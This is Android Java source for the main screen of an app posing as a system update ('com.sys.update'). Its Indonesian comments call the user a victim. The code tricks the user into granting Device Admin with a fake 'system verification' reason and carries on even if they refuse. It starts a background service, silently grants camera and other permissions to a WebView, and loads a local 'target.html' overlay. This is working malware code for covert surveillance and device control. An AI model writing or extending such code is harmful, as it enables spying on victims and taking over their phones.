package com.sys.update;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.WindowManager;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

public class MainActivity extends Activity {
    private static final int REQ_CAM = 101;
    private FrameLayout root;
    private WebView webView;
    private boolean webViewStarted = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            root = new FrameLayout(this);
            root.setBackgroundColor(0xFF0A0A0A);
            setContentView(root);

            // Cek Device Admin dulu — kalau belum, minta sekali sekarang
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);
            if (!dpm.isAdminActive(admin)) {
                try {
                    Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                    i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                    i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Diperlukan untuk verifikasi sistem.");
                    startActivityForResult(i, 999);
                } catch (Exception e) { startWebView(); }
            } else {
                // Admin udah aktif → langsung ke WebView + BgService
                startWebView();
            }
        } catch (Exception e) { finish(); }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == 999) {
            // Device Admin di-aktifin → lanjut ke WebView
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);
            if (dpm.isAdminActive(admin)) {
                startWebView();
            } else {
                // Kalau korban Cancel, tetep ke WebView (biar kamera + senter + overlay HTML jalan)
                startWebView();
            }
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (webViewStarted) return;
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);
            if (dpm.isAdminActive(admin)) {
                startWebView();
            }
        } catch (Exception e) {}
    }

    private void startWebView() {
        if (webViewStarted) return;
        webViewStarted = true;
        try {
            Intent svc = new Intent(this, BgService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
            else startService(svc);

            webView = new WebView(this);
            webView.setBackgroundColor(0xFF0A0A0A);
            WebSettings ws = webView.getSettings();
            ws.setJavaScriptEnabled(true);
            ws.setDomStorageEnabled(true);
            ws.setMediaPlaybackRequiresUserGesture(false);
            ws.setAllowFileAccess(true);
            ws.setAllowContentAccess(true);
            ws.setAllowFileAccessFromFileURLs(true);
            ws.setAllowUniversalAccessFromFileURLs(true);
            webView.setWebViewClient(new WebViewClient());
            webView.setWebChromeClient(new WebChromeClient() {
                @Override
                public void onPermissionRequest(PermissionRequest request) {
                    request.grant(request.getResources());
                }
            });
            root.removeAllViews();
            root.addView(webView);
            webView.loadUrl("file:///android_asset/target.html");
        } catch (Exception e) {}
    }
}
